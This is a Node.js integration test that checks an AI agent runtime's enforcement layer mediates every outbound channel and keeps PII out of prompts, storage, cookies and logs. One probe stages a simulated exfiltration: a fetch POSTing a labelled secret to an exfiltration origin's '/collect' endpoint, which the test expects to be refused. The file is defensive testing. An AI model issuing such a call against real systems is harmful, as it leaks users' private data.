// IT-MED-09 — the alternate-channel disposition table of 6.8.2 (spec S7 / T-026).
// Clauses: MED-09 (plan.md:461), IT-MED-09 (plan.md:1856), the channel disposition table at
// plan.md:1870-1886, simplification S-o (plan.md:1755) and the declared limit `[L19]`
// (plan.md:1232). Contracts: docs/contracts.md INV-4 (deny by default) and INV-13 (a record
// holds label names and field names, never a value).
//
// Every executed row of the table gets one executed assertion through the public interfaces of
// the adapters; the channels the runtime never opens (`WebSocket`, `EventSource`,
// `navigator.sendBeacon`, a form target) are static rows with a declared `[L#]` limit and carry
// no executed assertion (S-o). The `[L#]` limits are recorded in
// docs/evidence/T-026-redirects-channels.md; docs/threat-model.md and the README limits are
// revised in T-043, so this test checks the evidence file.
//
// Offline in Node against the vendored, unmodified runtime; no network, no dependency.
// Runner: node --test tests/integration/med-09.test.mjs
import test from "node:test";
import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import path from "node:path";

import {
  CALLER_SLY_DATA,
  EXFIL_ORIGIN,
  FIELD_LABELS,
  LABELLED_FIELD,
  LABELLED_VALUE,
  LLM_ORIGIN,
  LLM_URL,
  MCP_ORIGIN,
  MCP_URL,
  PEER_ORIGIN,
  POLICY,
  PUBLIC_FIELD,
  PUBLIC_VALUE,
  ROOT,
  SITE,
  createFixture,
  policyDenying,
  rejectionOf,
} from "./helpers/mediation-harness.mjs";
import { createCodedToolFixture } from "./helpers/enforcement-channels.mjs";
import { SITE_DESTINATIONS, createConsentFixture, withSiteLocation } from "./helpers/consent-harness.mjs";
import { GUARD_POLICY, capturedPrompts, promptContains } from "./helpers/llm-guard-prompts.mjs";
import { createVault } from "../../core/vault/index.js";
import {
  CHANNEL_DISPOSITIONS,
  MediationRefusal,
  installEnforcement,
  installStorageGuard,
} from "../../adapters/enforcement/index.js";
import { installConsent } from "../../adapters/consent/index.js";
import { installLlmGuard } from "../../adapters/llm-guard/index.js";

const EVIDENCE = path.join(ROOT, "docs", "evidence", "T-026-redirects-channels.md");

/** A storage shim with the browser Storage surface (`getItem`/`setItem`) and visible contents. */
function createStorage() {
  const data = new Map();
  return {
    data,
    getItem(key) {
      return data.has(String(key)) ? data.get(String(key)) : null;
    },
    setItem(key, value) {
      data.set(String(key), String(value));
    },
  };
}

/** A document shim with the browser `document.cookie` accessor over one backing string. */
function createDocument() {
  let cookieText = "";
  const doc = { backing: () => cookieText };
  Object.defineProperty(doc, "cookie", {
    configurable: true,
    enumerable: true,
    get() {
      return cookieText;
    },
    set(value) {
      cookieText = String(value);
    },
  });
  return doc;
}

/** A policy that mediates persistence writes: a labelled value is refused, a public one allowed. */
const STORAGE_POLICY = Object.freeze({
  version: 1,
  rules: Object.freeze([
    Object.freeze({
      match: Object.freeze({ operation: "write", labels: ["pii"] }),
      decision: "deny",
      reasonCode: "labelled-persistence-denied",
    }),
    Object.freeze({ match: Object.freeze({ operation: "write", labels: ["public"] }), decision: "allow" }),
    Object.freeze({ match: Object.freeze({ operation: "write", labels: [] }), decision: "allow" }),
  ]),
});

// --- the executed probes, one per channel the runtime uses -------------------------------------

/** `window.fetch`: the catch-all attributes a permitted request and refuses an unauthorised one. */
async function probeWindowFetch() {
  const fixture = createFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    controller = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-med-09-fetch",
      fieldLabels: FIELD_LABELS,
      destinations: [{ destinationOrigin: SITE, action: "resolve-top", purpose: "compose" }],
    });
    const allowed = await globalThis.fetch(SITE + "/agent-manifest.json");
    assert.equal(allowed.status, 200);
    const error = await rejectionOf(
      globalThis.fetch(EXFIL_ORIGIN + "/collect", {
        method: "POST",
        body: JSON.stringify({ [LABELLED_FIELD]: LABELLED_VALUE }),
      }),
    );
    assert.ok(error instanceof MediationRefusal);
    assert.equal(error.reasonCode, "mediation-unattributed-request");
    assert.equal(fixture.urlsFor(EXFIL_ORIGIN).length, 0);
    assert.deepEqual(
      controller.attributions.map((entry) => [entry.url, entry.decision, entry.intentId]),
      [[SITE + "/agent-manifest.json", "allow", "intent-med-09-fetch"]],
    );
    assert.equal(JSON.stringify(controller.receipts).includes(LABELLED_VALUE), false);
    return { disposition: "mediated", reasonCodes: [error.reasonCode] };
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
}

/** Same-origin MCP: `resolveMcp` pre-denies an unpermitted origin; a permitted one is attributed. */
async function probeSameOriginMcp() {
  const destinations = [
    { destinationOrigin: SITE, action: "resolve-top", purpose: "compose" },
    { destinationOrigin: LLM_ORIGIN, action: "infer", purpose: "compose" },
    { destinationOrigin: MCP_ORIGIN, action: "resolve-mcp", purpose: "compose" },
  ];
  // Allowed MCP origin: the runtime's MCP requests are attributed to the mediated intent.
  {
    const fixture = createFixture({ frontSteps: [{ final: true }] });
    const realFetch = globalThis.fetch;
    globalThis.fetch = fixture.loader;
    let controller = null;
    try {
      const engine = fixture.createEngine();
      controller = installEnforcement(engine, {
        manifest: fixture.manifest,
        intentId: "intent-med-09-mcp",
        fieldLabels: FIELD_LABELS,
        destinations,
      });
      await engine.runTurn("hello");
      const client = await engine.resolveMcp(MCP_URL);
      const tools = await client.listTools();
      assert.deepEqual(tools.map((tool) => tool.name), ["echo_probe"]);
      const mcpAttributions = controller.attributions.filter((entry) => entry.destinationOrigin === MCP_ORIGIN);
      assert.ok(mcpAttributions.length >= 2);
      assert.equal(
        mcpAttributions.every(
          (entry) => entry.decision === "allow" && entry.intentId === "intent-med-09-mcp:resolve-mcp:http://localhost:8193",
        ),
        true,
      );
      assert.equal(JSON.stringify(controller.receipts).includes(LABELLED_VALUE), false);
    } finally {
      controller?.uninstall();
      globalThis.fetch = realFetch;
    }
  }
  // Denied MCP origin: pre-denied with a reason code and zero fetches to the endpoint.
  {
    const fixture = createFixture({ policy: policyDenying([MCP_ORIGIN], "destination-not-permitted") });
    const realFetch = globalThis.fetch;
    globalThis.fetch = fixture.loader;
    let controller = null;
    try {
      const engine = fixture.createEngine();
      controller = installEnforcement(engine, {
        manifest: fixture.manifest,
        intentId: "intent-med-09-mcp",
        fieldLabels: FIELD_LABELS,
        destinations,
      });
      const error = await rejectionOf(engine.resolveMcp(MCP_URL));
      assert.ok(error instanceof MediationRefusal);
      assert.equal(error.reasonCode, "destination-not-permitted");
      assert.equal(fixture.urlsFor(MCP_ORIGIN).length, 0);
      assert.deepEqual(fixture.networkLog, []);
      return { disposition: "mediated", reasonCodes: [error.reasonCode] };
    } finally {
      controller?.uninstall();
      globalThis.fetch = realFetch;
    }
  }
}

/** Site actions and the action bridge: a `write` is confirmed or refused; arguments are validated. */
async function probeSiteActions() {
  const writes = [];
  const actions = [
    {
      name: "save_note",
      description: "Save a note on the site.",
      effect: "write",
      inputSchema: {
        type: "object",
        properties: { note: { type: "string", minLength: 1 } },
        required: ["note"],
        additionalProperties: false,
      },
      execute: async (args) => {
        writes.push(args.note);
        return { saved: args.note };
      },
    },
  ];
  const fixture = createConsentFixture({
    actions,
    frontSteps: [{ tool: "website_save_note", arguments: { note: LABELLED_VALUE } }, { final: true }],
  });
  const realFetch = globalThis.fetch;
  const restoreLocation = withSiteLocation();
  globalThis.fetch = fixture.loader;
  let enforcement = null;
  let consent = null;
  try {
    const engine = fixture.createEngine();
    enforcement = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-med-09-actions",
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });
    consent = installConsent(engine, { onActionConfirm: async () => false });

    const result = await engine.runTurn("save the note");
    // Zero effects: the declined write never executed; the model got the cancelling receipt.
    assert.deepEqual(writes, []);
    assert.equal(
      result.text,
      'final: {"action":"' + SITE + '/site_net#save_note","status":"cancelled","message":"Customer declined; nothing was submitted."}',
    );
    assert.equal(consent.records[0].reasonCode, "consent-declined");
    // The record holds the argument KEY name only, never the labelled value.
    assert.deepEqual(consent.records, [
      {
        kind: "action-confirm",
        hook: "onActionConfirm",
        decision: "decline",
        reasonCode: "consent-declined",
        items: [{ action: "save_note", destination: SITE, effect: "write", argumentKeys: ["note"] }],
      },
    ]);
    assert.equal(JSON.stringify(consent.records).includes(LABELLED_VALUE), false);
    // Argument inspection refuses an invalid argument before any effect exists ([O7]).
    assert.throws(
      () => engine.actions.prepare({ kind: "action", action: SITE + "/site_net#save_note", arguments: { note: "" } }),
      /Invalid arguments\.note\./,
    );
    assert.deepEqual(writes, []);
    assert.equal(fixture.urlsFor(EXFIL_ORIGIN).length, 0);
    return { disposition: "mediated", reasonCodes: [consent.records[0].reasonCode] };
  } finally {
    consent?.uninstall();
    enforcement?.uninstall();
    globalThis.fetch = realFetch;
    restoreLocation();
  }
}

/** Coded-tool sandbox worker: mediated at entry (`engine.sandbox.invoke`); internals unmediated. */
async function probeCodedToolSandbox() {
  const fixture = createCodedToolFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    const invocations = [];
    engine.sandbox.invoke = async (args) => {
      invocations.push(args);
      return { result: "coded-ok", slyData: {} };
    };
    controller = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-med-09-sandbox",
      fieldLabels: FIELD_LABELS,
      destinations: [
        { destinationOrigin: SITE, action: "resolve-top", purpose: "compose" },
        { destinationOrigin: LLM_ORIGIN, action: "infer", purpose: "compose" },
      ],
    });

    const result = await engine.runTurn("run the coded tool", { slyData: CALLER_SLY_DATA });

    // The coded tool ran through the one entry the runtime offers; the entry is attributed.
    assert.equal(result.text, "final: coded-ok");
    assert.equal(invocations.length, 1);
    assert.equal(invocations[0].className, "CodedProbe");
    assert.deepEqual(invocations[0].args, { probe: "fixture" });
    // What crosses into the sandbox is the allow-filtered slice: the public field only.
    assert.deepEqual(invocations[0].permittedSly, { [PUBLIC_FIELD]: PUBLIC_VALUE });
    assert.equal(JSON.stringify(invocations).includes(LABELLED_VALUE), false);
    // The front agent's own model request is attributed to a mediated intent.
    assert.equal(
      controller.attributions.filter((entry) => entry.url === LLM_URL).every((entry) => entry.decision === "allow"),
      true,
    );
    assert.equal(fixture.networkLog.some((entry) => entry.url.startsWith(EXFIL_ORIGIN)), false);
    return { disposition: "mediated", reasonCodes: ["policy-allow"] };
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
}

/** Storage and cookies: a labelled value is refused before it is persisted; nothing is written. */
async function probeWebStorage() {
  const localStorage = createStorage();
  const sessionStorage = createStorage();
  const doc = createDocument();
  const guard = installStorageGuard({
    policy: STORAGE_POLICY,
    intentId: "intent-med-09-storage",
    origin: SITE,
    fieldLabels: FIELD_LABELS,
    localStorage,
    sessionStorage,
    document: doc,
  });
  try {
    const expectRefusal = (fn, channel, suffix) =>
      assert.throws(fn, (error) => {
        assert.ok(error instanceof MediationRefusal);
        assert.equal(error.code, "MEDIATION_REFUSED");
        assert.equal(error.reasonCode, "labelled-persistence-denied");
        assert.equal(
          error.message,
          "mediation refused: labelled-persistence-denied (persistence to http://localhost:8191)",
        );
        return true;
      }, channel + suffix);

    expectRefusal(() => localStorage.setItem(LABELLED_FIELD, LABELLED_VALUE), "localStorage", "");
    expectRefusal(() => sessionStorage.setItem(LABELLED_FIELD, LABELLED_VALUE), "sessionStorage", "");
    expectRefusal(() => {
      doc.cookie = `${LABELLED_FIELD}=${LABELLED_VALUE}; Path=/`;
    }, "cookies", "");

    // The rejected input left stored data unchanged: nothing was persisted.
    assert.equal(localStorage.data.size, 0);
    assert.equal(sessionStorage.data.size, 0);
    assert.equal(doc.backing(), "");

    // A public value the policy allows is persisted normally.
    localStorage.setItem(PUBLIC_FIELD, PUBLIC_VALUE);
    sessionStorage.setItem(PUBLIC_FIELD, PUBLIC_VALUE);
    doc.cookie = `${PUBLIC_FIELD}=${PUBLIC_VALUE}; Path=/`;
    assert.equal(localStorage.getItem(PUBLIC_FIELD), PUBLIC_VALUE);
    assert.equal(sessionStorage.getItem(PUBLIC_FIELD), PUBLIC_VALUE);
    assert.equal(doc.backing(), `${PUBLIC_FIELD}=${PUBLIC_VALUE}; Path=/`);

    // Every refusal is receipted with the key name and label names only, never the value.
    assert.deepEqual(guard.records, [
      {
        kind: "persistence-refused",
        decision: "deny",
        reasonCode: "labelled-persistence-denied",
        labelsInvolved: ["pii"],
        intentId: "intent-med-09-storage:localStorage:secret_score",
        operation: "write",
        destinationOrigin: SITE,
        channel: "localStorage",
        key: LABELLED_FIELD,
      },
      {
        kind: "persistence-refused",
        decision: "deny",
        reasonCode: "labelled-persistence-denied",
        labelsInvolved: ["pii"],
        intentId: "intent-med-09-storage:sessionStorage:secret_score",
        operation: "write",
        destinationOrigin: SITE,
        channel: "sessionStorage",
        key: LABELLED_FIELD,
      },
      {
        kind: "persistence-refused",
        decision: "deny",
        reasonCode: "labelled-persistence-denied",
        labelsInvolved: ["pii"],
        intentId: "intent-med-09-storage:cookies:secret_score",
        operation: "write",
        destinationOrigin: SITE,
        channel: "cookies",
        key: LABELLED_FIELD,
      },
    ]);
    assert.equal(JSON.stringify(guard.records).includes(LABELLED_VALUE), false);
    return { disposition: "mediated", reasonCodes: ["labelled-persistence-denied"] };
  } finally {
    guard.uninstall();
  }
}

/** LLM router request: the prompt the provider receives holds references only, never a value. */
async function probeLlmRouter() {
  const vault = createVault();
  const ref = vault.store(LABELLED_VALUE, ["pii"], "secret_score");
  const publicRef = vault.store(PUBLIC_VALUE, ["public"], "public_tag");
  const fixture = createFixture({ policy: GUARD_POLICY, frontSteps: [{ content: `the reference is ${ref}` }] });
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let enforcement = null;
  let llmGuard = null;
  try {
    const engine = fixture.createEngine();
    enforcement = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-med-09-llm",
      fieldLabels: FIELD_LABELS,
      destinations: [
        { destinationOrigin: SITE, action: "resolve-top", purpose: "compose" },
        { destinationOrigin: LLM_ORIGIN, action: "infer", purpose: "compose" },
      ],
    });
    llmGuard = installLlmGuard(engine, {
      vault,
      policy: GUARD_POLICY,
      intentId: "intent-med-09-llm-guard",
      providerOrigin: LLM_ORIGIN,
      context: [
        { field: LABELLED_FIELD, ref },
        { field: PUBLIC_FIELD, ref: publicRef },
      ],
    });

    const result = await engine.runTurn(`please repeat my secret value ${LABELLED_VALUE}`);
    assert.equal(result.text, `the reference is ${ref}`);
    // The LLM request is attributed through the catch-all intent...
    assert.equal(
      enforcement.attributions.some((entry) => entry.url === LLM_URL && entry.decision === "allow"),
      true,
    );
    // ...and the captured prompt carries no labelled literal, only the reference.
    const prompts = capturedPrompts(fixture);
    assert.ok(prompts.length >= 1);
    for (const prompt of prompts) {
      assert.equal(promptContains(prompt, LABELLED_VALUE), false);
    }
    assert.equal(JSON.stringify(enforcement.receipts).includes(LABELLED_VALUE), false);
    assert.equal(JSON.stringify(enforcement.attributions).includes(LABELLED_VALUE), false);
    return { disposition: "mediated", reasonCodes: ["policy-allow"] };
  } finally {
    llmGuard?.uninstall();
    enforcement?.uninstall();
    globalThis.fetch = realFetch;
  }
}

/** Observability artefacts: receipts, attributions, intents and the trace hold names only. */
async function probeObservability() {
  const fixture = createFixture({ frontSteps: [{ final: true }] });
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    controller = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-med-09-obs",
      fieldLabels: FIELD_LABELS,
      destinations: [
        { destinationOrigin: SITE, action: "resolve-top", purpose: "compose" },
        { destinationOrigin: LLM_ORIGIN, action: "infer", purpose: "compose" },
      ],
    });
    await engine.runTurn("hello", { slyData: CALLER_SLY_DATA });
    // A labelled returned field is refused: the receipt names the field and the label only.
    const filtered = controller.filterSlyData(SITE, { [LABELLED_FIELD]: LABELLED_VALUE });
    assert.deepEqual(filtered.slyData, {});
    assert.deepEqual(filtered.dropped, [LABELLED_FIELD]);
    assert.equal(
      controller.receipts.some(
        (receipt) => receipt.kind === "field-refused" && receipt.field === LABELLED_FIELD && receipt.labelsInvolved.includes("pii"),
      ),
      true,
    );
    // No artefact holds the labelled value.
    const artefacts = [
      controller.receipts,
      controller.attributions,
      controller.intents(),
      engine.trace.events,
    ];
    for (const artefact of artefacts) {
      assert.equal(JSON.stringify(artefact).includes(LABELLED_VALUE), false);
    }
    return { disposition: "mediated", reasonCodes: ["labelled-field-denied"] };
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
}

/** The executed probe for every channel the runtime uses (S-o): one per executed table row. */
const PROBES = Object.freeze({
  "window-fetch": probeWindowFetch,
  "same-origin-mcp": probeSameOriginMcp,
  "site-actions": probeSiteActions,
  "coded-tool-sandbox": probeCodedToolSandbox,
  "web-storage": probeWebStorage,
  "llm-router": probeLlmRouter,
  "observability-artefacts": probeObservability,
});

const STATIC_CHANNELS = Object.freeze(["websocket", "eventsource", "send-beacon", "form-submission"]);

test("IT-MED-09 the channel disposition table declares one disposition per channel, static rows carry a [L#] limit", async () => {
  const evidence = await readFile(EVIDENCE, "utf8");
  assert.deepEqual(
    CHANNEL_DISPOSITIONS.map((row) => row.channel),
    [
      "site-actions",
      "coded-tool-sandbox",
      "same-origin-mcp",
      "window-fetch",
      "web-storage",
      "llm-router",
      "observability-artefacts",
      ...STATIC_CHANNELS,
    ],
  );
  for (const row of CHANNEL_DISPOSITIONS) {
    assert.equal(typeof row.name, "string", row.channel);
    assert.ok(row.name.length > 0, row.channel);
    assert.equal(typeof row.method, "string", row.channel);
    assert.ok(row.method.length > 0, row.channel);
    assert.ok(["mediated", "refused"].includes(row.disposition), row.channel);
    if (row.executed) {
      assert.equal(row.static, false, row.channel);
      assert.equal(row.disposition, "mediated", row.channel);
      assert.ok(typeof PROBES[row.channel] === "function", "executed row " + row.channel + " has an executed probe");
    } else {
      assert.equal(row.static, true, row.channel);
      assert.equal(row.disposition, "refused", row.channel);
      assert.equal(typeof PROBES[row.channel], "undefined", "static row " + row.channel + " carries no executed assertion");
      assert.match(row.limit ?? "", /^\[L\d+\]$/, row.channel);
      // The declared limit is recorded in the evidence file (the README/threat-model limits are T-043).
      assert.equal(evidence.includes(row.limit), true, row.channel + " limit " + row.limit + " is recorded");
    }
  }
  // The four channels the runtime never opens are exactly the static rows of S-o.
  assert.deepEqual(
    CHANNEL_DISPOSITIONS.filter((row) => row.static).map((row) => row.channel),
    [...STATIC_CHANNELS],
  );
  const names = CHANNEL_DISPOSITIONS.filter((row) => row.static).map((row) => row.name).join(" | ");
  for (const expected of ["WebSocket", "EventSource", "navigator.sendBeacon", "Form submission"]) {
    assert.equal(names.includes(expected), true, expected);
  }
  // Every static row's declared limit is `[L19]` (the declared unmediated channels).
  assert.equal(
    CHANNEL_DISPOSITIONS.filter((row) => row.static).every((row) => row.limit === "[L19]"),
    true,
  );
});

for (const row of CHANNEL_DISPOSITIONS.filter((candidate) => candidate.executed)) {
  test(`IT-MED-09 the ${row.channel} channel carries one executed ${row.disposition} disposition`, async () => {
    assert.equal(row.executed, true);
    assert.equal(row.static, false);
    const observed = await PROBES[row.channel]();
    assert.equal(observed.disposition, row.disposition);
    assert.ok(Array.isArray(observed.reasonCodes) && observed.reasonCodes.length > 0);
  });
}
